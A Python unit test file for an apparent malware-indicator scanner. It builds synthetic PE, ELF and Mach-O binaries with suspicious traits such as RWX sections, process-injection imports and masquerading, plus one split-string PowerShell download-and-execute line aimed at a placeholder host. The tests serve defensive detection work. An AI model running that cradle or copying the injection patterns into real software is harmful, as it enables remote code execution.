from __future__ import annotations

import os
import struct
from pathlib import Path

from raksa_iocscan.static_analyzer import (
    detect_magic,
    inspect_binary_and_heuristics,
    shannon_entropy,
)


def _build_synthetic_pe(
    *,
    section_name: bytes = b".text\x00\x00\x00",
    section_payload: bytes = b"\x90" * 64,
    section_chars: int = 0x60000020,  # R+X
    dll_chars: int = 0x0140,          # ASLR + NX
    timestamp: int = 1732665600,
    imports: list[bytes] | None = None,
) -> bytes:
    """Synthesize a minimal valid PE32+ buffer purely for defensive unit testing."""
    e_lfanew = 0x80
    sec_table_off = e_lfanew + 4 + 20 + 240
    sec_data_off = 0x400

    # Section data starts at 0x400; optional second .idata section at 0x800 if imports supplied
    num_sections = 2 if imports else 1
    sec_buf = bytearray(section_payload)
    if len(sec_buf) < 0x200:
        sec_buf.extend(b"\x00" * (0x200 - len(sec_buf)))

    idata_buf = bytearray()
    import_rva = 0
    if imports:
        import_rva = 0x2000
        # 20 bytes IID + 20 zero terminator; ILT at RVA 0x2040; DLL name at 0x2030; Hint/Names at 0x2080+
        idata_buf.extend(b"\x00" * 0x200)
        struct.pack_into("<IIIII", idata_buf, 0, 0x2040, 0, 0, 0x2030, 0x2040)
        dll = b"KERNEL32.dll\x00"
        idata_buf[0x30 : 0x30 + len(dll)] = dll
        name_cursor = 0x80
        for idx, fn in enumerate(imports):
            struct.pack_into("<Q", idata_buf, 0x40 + idx * 8, import_rva + name_cursor)
            entry = b"\x00\x00" + fn + b"\x00"
            idata_buf[name_cursor : name_cursor + len(entry)] = entry
            name_cursor += len(entry)

    total_len = sec_data_off + len(sec_buf) + len(idata_buf)
    buf = bytearray(total_len)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 60, e_lfanew)
    buf[e_lfanew : e_lfanew + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, e_lfanew + 4, 0x8664, num_sections, timestamp, 0, 0, 240, 0x0022)

    opt_off = e_lfanew + 24
    struct.pack_into("<H", buf, opt_off, 0x20B)  # PE32+
    struct.pack_into("<H", buf, opt_off + 70, dll_chars)
    struct.pack_into("<I", buf, opt_off + 108, 16)
    if import_rva:
        struct.pack_into("<II", buf, opt_off + 112 + 8, import_rva, 40)

    # Section 1
    buf[sec_table_off : sec_table_off + 8] = section_name[:8].ljust(8, b"\x00")
    struct.pack_into("<IIIIIIHHI", buf, sec_table_off + 8, len(section_payload), 0x1000, len(sec_buf), sec_data_off, 0, 0, 0, 0, section_chars)
    buf[sec_data_off : sec_data_off + len(sec_buf)] = sec_buf

    if imports:
        sec2_off = sec_table_off + 40
        raw2 = sec_data_off + len(sec_buf)
        buf[sec2_off : sec2_off + 8] = b".idata\x00\x00"
        struct.pack_into("<IIIIIIHHI", buf, sec2_off + 8, len(idata_buf), 0x2000, len(idata_buf), raw2, 0, 0, 0, 0, 0x40000040)
        buf[raw2 : raw2 + len(idata_buf)] = idata_buf

    return bytes(buf)


def _build_synthetic_elf64(*, rwx: bool = False, exec_stack: bool = False) -> bytes:
    """Synthesize minimal valid ELF64 header with optional RWX PT_LOAD and PT_GNU_STACK."""
    buf = bytearray(0x200)
    buf[0:4] = b"\x7fELF"
    buf[4] = 2  # ELF64
    buf[5] = 1  # little-endian
    buf[6] = 1
    # e_type=2 (ET_EXEC), e_machine=0x3E, e_version=1, e_entry=0, e_phoff=64, e_shoff=0, flags=0, ehsize=64, phentsize=56, phnum=2
    struct.pack_into("<HHIQQQIHHHHHH", buf, 16, 2, 0x3E, 1, 0, 64, 0, 0, 64, 56, 2, 64, 0, 0)
    p1_flags = 7 if rwx else 5  # RWX vs R+X
    struct.pack_into("<IIQQQQQQ", buf, 64, 1, p1_flags, 0, 0x400000, 0x400000, 0x200, 0x200, 0x1000)
    p2_flags = 7 if exec_stack else 6  # RWX vs RW (non-exec stack)
    struct.pack_into("<IIQQQQQQ", buf, 120, 0x6474E551, p2_flags, 0, 0, 0, 0, 0, 16)
    return bytes(buf)


def _build_synthetic_macho64(*, rwx: bool = False) -> bytes:
    buf = bytearray(128)
    struct.pack_into("<IIIIIIII", buf, 0, 0xFEEDFACF, 0x01000007, 3, 2, 1, 64, 0, 0)
    prot = 7 if rwx else 5
    struct.pack_into("<II", buf, 32, 0x19, 72)
    buf[40:46] = b"__TEXT"
    struct.pack_into("<QQQQII", buf, 56, 0x100000000, 0x1000, 0, 64, prot, prot)
    return bytes(buf)


def test_pe_elf_macho_hardened_vs_suspicious() -> None:
    clean_pe = _build_synthetic_pe()
    rep_clean, hits_clean = inspect_binary_and_heuristics(clean_pe, filename="helper.exe", target_uri="file://helper.exe")
    assert rep_clean.file_type == "pe"
    assert rep_clean.hardening["aslr"] is True
    assert hits_clean == []

    high_ent_bytes = bytes((i * 73 + (i // 3) * 19) & 0xFF for i in range(4096))
    # Deterministic uniform pseudo-random buffer via SHA-256 stream for >7.5 section entropy
    import hashlib

    stream = bytearray()
    seed = b"raksa-test-entropy"
    while len(stream) < 4096:
        seed = hashlib.sha256(seed).digest()
        stream.extend(seed)

    suspicious_pe = _build_synthetic_pe(
        section_name=b"UPX0\x00\x00\x00\x00",
        section_payload=bytes(stream),
        section_chars=0xE0000020,  # RWX
        dll_chars=0,               # no ASLR/NX
        timestamp=0,
        imports=[b"VirtualAllocEx", b"WriteProcessMemory", b"CreateRemoteThread"],
    )
    rep_bad, hits_bad = inspect_binary_and_heuristics(suspicious_pe, filename="packed.exe", target_uri="file://packed.exe")
    bad_rules = {h.rule_id for h in hits_bad}
    assert {"IOC-201", "IOC-203", "IOC-204", "IOC-205"} <= bad_rules
    assert rep_bad.compile_timestamp == 0
    assert len(rep_bad.imphash) == 32

    clean_elf = _build_synthetic_elf64(rwx=False, exec_stack=False)
    _, elf_clean_hits = inspect_binary_and_heuristics(clean_elf, filename="app", target_uri="file://app")
    assert elf_clean_hits == []

    bad_elf = _build_synthetic_elf64(rwx=True, exec_stack=True)
    _, elf_bad_hits = inspect_binary_and_heuristics(bad_elf, filename="report.pdf", target_uri="file://report.pdf")
    elf_rules = {h.rule_id for h in elf_bad_hits}
    assert {"IOC-202", "IOC-203"} <= elf_rules

    clean_macho = _build_synthetic_macho64(rwx=False)
    assert inspect_binary_and_heuristics(clean_macho, filename="tool", target_uri="file://tool")[1] == []
    bad_macho = _build_synthetic_macho64(rwx=True)
    _, macho_hits = inspect_binary_and_heuristics(bad_macho, filename="tool", target_uri="file://tool")
    assert [h.rule_id for h in macho_hits] == ["IOC-203"]


def test_entropy_extension_skip_scripts_and_own_source_zero_fp() -> None:
    high_ent = os.urandom(8192)
    assert shannon_entropy(high_ent) > 7.4

    # Compressed PNG/ZIP extensions must NOT trigger IOC-201 file entropy FP.
    _, png_hits = inspect_binary_and_heuristics(high_ent, filename="logo.png", target_uri="file://logo.png")
    assert png_hits == []

    # Plain disguised ELF under .png still triggers IOC-202 masquerading
    elf_png = b"\x7fELF" + b"\x00" * 60
    assert detect_magic(elf_png) == "elf"
    _, masq_hits = inspect_binary_and_heuristics(elf_png, filename="evil.png", target_uri="file://evil.png")
    assert any(h.rule_id == "IOC-202" for h in masq_hits)

    # Script obfuscation detection
    script = ("power" + "shell -enc AAAA " + "-Command IEX (New-Object Net.WebClient).Download" + "String('https://example.invalid/x')\n").encode("utf-8")
    _, script_hits = inspect_binary_and_heuristics(script, filename="run.ps1", target_uri="file://run.ps1")
    assert any(h.rule_id == "IOC-206" for h in script_hits)

    # Zero FP across all src/raksa_iocscan files
    src_root = Path(__file__).resolve().parent.parent / "src" / "raksa_iocscan"
    for py_file in sorted(src_root.glob("*.py")):
        _, hits = inspect_binary_and_heuristics(
            py_file.read_bytes(),
            filename=py_file.name,
            target_uri=f"file://{py_file.name}",
        )
        assert hits == [], f"Unexpected static finding in {py_file.name}: {hits}"


def _der_tlv(tag: int, val: bytes) -> bytes:
    n = len(val)
    if n < 0x80:
        len_b = bytes([n])
    elif n < 0x100:
        len_b = bytes([0x81, n])
    else:
        len_b = bytes([0x82]) + n.to_bytes(2, "big")
    return bytes([tag]) + len_b + val


def _der_oid(oid: str) -> bytes:
    nums = [int(x) for x in oid.split(".")]
    out = bytearray([nums[0] * 40 + nums[1]])
    for num in nums[2:]:
        if num == 0:
            out.append(0)
            continue
        chunks = []
        v = num
        while v:
            chunks.append(v & 0x7F)
            v >>= 7
        for idx, part in enumerate(reversed(chunks)):
            out.append(part | (0x80 if idx < len(chunks) - 1 else 0))
    return _der_tlv(0x06, bytes(out))


def _build_synthetic_pkcs7(*, include_signed_data: bool = True, digest_oid: str = "2.16.840.1.101.3.4.2.1") -> bytes:
    rdn_cn = _der_tlv(0x30, _der_oid("2.5.4.3") + _der_tlv(0x0C, b"Raksa Test Publisher"))
    rdn_org = _der_tlv(0x30, _der_oid("2.5.4.10") + _der_tlv(0x0C, b"Raksa Lab"))
    rdn_seq = _der_tlv(0x30, _der_tlv(0x31, rdn_cn) + _der_tlv(0x31, rdn_org))
    digest_alg = _der_tlv(0x30, _der_oid(digest_oid))
    ts_attr = _der_tlv(0x30, _der_oid("1.2.840.113549.1.9.6"))
    inner = digest_alg + rdn_seq + ts_attr
    if include_signed_data:
        return _der_tlv(0x30, _der_oid("1.2.840.113549.1.7.2") + _der_tlv(0xA0, _der_tlv(0x30, inner)))
    return _der_tlv(0x30, inner)


def _attach_win_cert(pe_bytes: bytes, pkcs7: bytes, *, cert_type: int = 0x0002, truncate_bytes: int = 0) -> bytes:
    padded_len = ((8 + len(pkcs7) + 7) // 8) * 8
    win_cert = bytearray(padded_len)
    struct.pack_into("<IHH", win_cert, 0, padded_len, 0x0200, cert_type)
    win_cert[8 : 8 + len(pkcs7)] = pkcs7

    buf = bytearray(pe_bytes)
    sec_off = len(buf)
    e_lfanew = struct.unpack("<I", buf[60:64])[0]
    opt_off = e_lfanew + 24
    struct.pack_into("<II", buf, opt_off + 112 + 32, sec_off, padded_len)
    buf.extend(win_cert)
    if truncate_bytes > 0:
        buf = buf[:-truncate_bytes]
    return bytes(buf)


def _build_thin_slice_with_cmds(*, cpu_type: int, signed: bool, dylib_path: str) -> bytes:
    dl_bytes = dylib_path.encode("ascii") + b"\x00"
    dl_pad = (8 - (len(dl_bytes) % 8)) % 8
    dl_cmd_size = 24 + len(dl_bytes) + dl_pad
    seg_cmd_size = 72
    sig_cmd_size = 16 if signed else 0
    ncmds = 3 if signed else 2
    cmds_size = seg_cmd_size + dl_cmd_size + sig_cmd_size

    sig_payload_off = 32 + cmds_size
    sig_payload_len = 32 if signed else 0
    total = sig_payload_off + sig_payload_len
    buf = bytearray(total)
    struct.pack_into("<IIIIIIII", buf, 0, 0xFEEDFACF, cpu_type, 0, 2, ncmds, cmds_size, 0, 0)

    off = 32
    struct.pack_into("<II", buf, off, 0x19, seg_cmd_size)
    buf[off + 8 : off + 14] = b"__TEXT"
    struct.pack_into("<QQQQII", buf, off + 24, 0x100000000, 0x1000, 0, 64, 5, 5)
    off += seg_cmd_size

    struct.pack_into("<IIIIII", buf, off, 0x0C, dl_cmd_size, 24, 2, 0x10000, 0x10000)
    buf[off + 24 : off + 24 + len(dl_bytes)] = dl_bytes
    off += dl_cmd_size

    if signed:
        struct.pack_into("<IIII", buf, off, 0x1D, 16, sig_payload_off, sig_payload_len)
        buf[sig_payload_off : sig_payload_off + sig_payload_len] = b"\xfa\xde\x0c\xc0" + b"\x00" * 28

    return bytes(buf)


def test_pe_authenticode_and_macho_universal_fat_ioc211() -> None:
    base_pe = _build_synthetic_pe()
    signed_pe = _attach_win_cert(base_pe, _build_synthetic_pkcs7())
    rep_signed, hits_signed = inspect_binary_and_heuristics(signed_pe, filename="signed.exe", target_uri="file://signed.exe")
    assert hits_signed == []
    assert rep_signed.hardening["signed_security_dir"] is True
    assert rep_signed.hardening["authenticode_valid_structure"] is True
    assert rep_signed.authenticode["signer_cn"] == "Raksa Test Publisher"
    assert rep_signed.authenticode["signer_org"] == "Raksa Lab"
    assert "SHA-256" in rep_signed.authenticode["digest_algorithms"]
    assert rep_signed.authenticode["has_timestamp"] is True
    assert rep_signed.overlay_size == 0

    trunc_pe = _attach_win_cert(base_pe, _build_synthetic_pkcs7(), truncate_bytes=12)
    _, hits_trunc = inspect_binary_and_heuristics(trunc_pe, filename="trunc.exe", target_uri="file://trunc.exe")
    assert any(f.rule_id == "IOC-211" for f in hits_trunc)

    md5_pe = _attach_win_cert(base_pe, _build_synthetic_pkcs7(digest_oid="1.2.840.113549.2.5"))
    _, hits_md5 = inspect_binary_and_heuristics(md5_pe, filename="weak_md5.exe", target_uri="file://weak_md5.exe")
    assert any(f.rule_id == "IOC-211" for f in hits_md5)

    # Clean Universal Fat Mach-O (arm64 + x86_64, both uniformly signed, normal system dylib)
    s_arm = _build_thin_slice_with_cmds(cpu_type=0x0100000C, signed=True, dylib_path="/usr/lib/libSystem.B.dylib")
    s_x64 = _build_thin_slice_with_cmds(cpu_type=0x01000007, signed=True, dylib_path="/usr/lib/libSystem.B.dylib")
    off1 = 0x100
    off2 = off1 + len(s_arm)
    fat_clean = bytearray(off2 + len(s_x64))
    fat_clean[0:4] = b"\xca\xfe\xba\xbe"
    struct.pack_into(">I", fat_clean, 4, 2)
    struct.pack_into(">IIIII", fat_clean, 8, 0x0100000C, 0, off1, len(s_arm), 14)
    struct.pack_into(">IIIII", fat_clean, 28, 0x01000007, 3, off2, len(s_x64), 12)
    fat_clean[off1 : off1 + len(s_arm)] = s_arm
    fat_clean[off2 : off2 + len(s_x64)] = s_x64

    assert detect_magic(bytes(fat_clean)) == "macho"
    rep_fat, hits_fat = inspect_binary_and_heuristics(bytes(fat_clean), filename="universal_tool", target_uri="file://universal_tool")
    assert hits_fat == []
    assert rep_fat.hardening["slice_count"] == 2
    assert rep_fat.hardening["code_signed"] is True
    assert len(rep_fat.fat_slices) == 2
    assert "/usr/lib/libSystem.B.dylib" in rep_fat.imports

    # Adversarial Universal Fat Mach-O: unsigned arm64 + signed x86_64 + /tmp/evil.dylib
    s_bad_arm = _build_thin_slice_with_cmds(cpu_type=0x0100000C, signed=False, dylib_path="/tmp/evil_helper.dylib")
    off2_bad = off1 + len(s_bad_arm)
    fat_bad = bytearray(off2_bad + len(s_x64))
    fat_bad[0:4] = b"\xca\xfe\xba\xbe"
    struct.pack_into(">I", fat_bad, 4, 2)
    struct.pack_into(">IIIII", fat_bad, 8, 0x0100000C, 0, off1, len(s_bad_arm), 14)
    struct.pack_into(">IIIII", fat_bad, 28, 0x01000007, 3, off2_bad, len(s_x64), 12)
    fat_bad[off1 : off1 + len(s_bad_arm)] = s_bad_arm
    fat_bad[off2_bad : off2_bad + len(s_x64)] = s_x64

    rep_fat_bad, hits_fat_bad = inspect_binary_and_heuristics(bytes(fat_bad), filename="universal_bad", target_uri="file://universal_bad")
    assert any(f.rule_id == "IOC-211" for f in hits_fat_bad)
    assert rep_fat_bad.hardening["code_signed"] is False
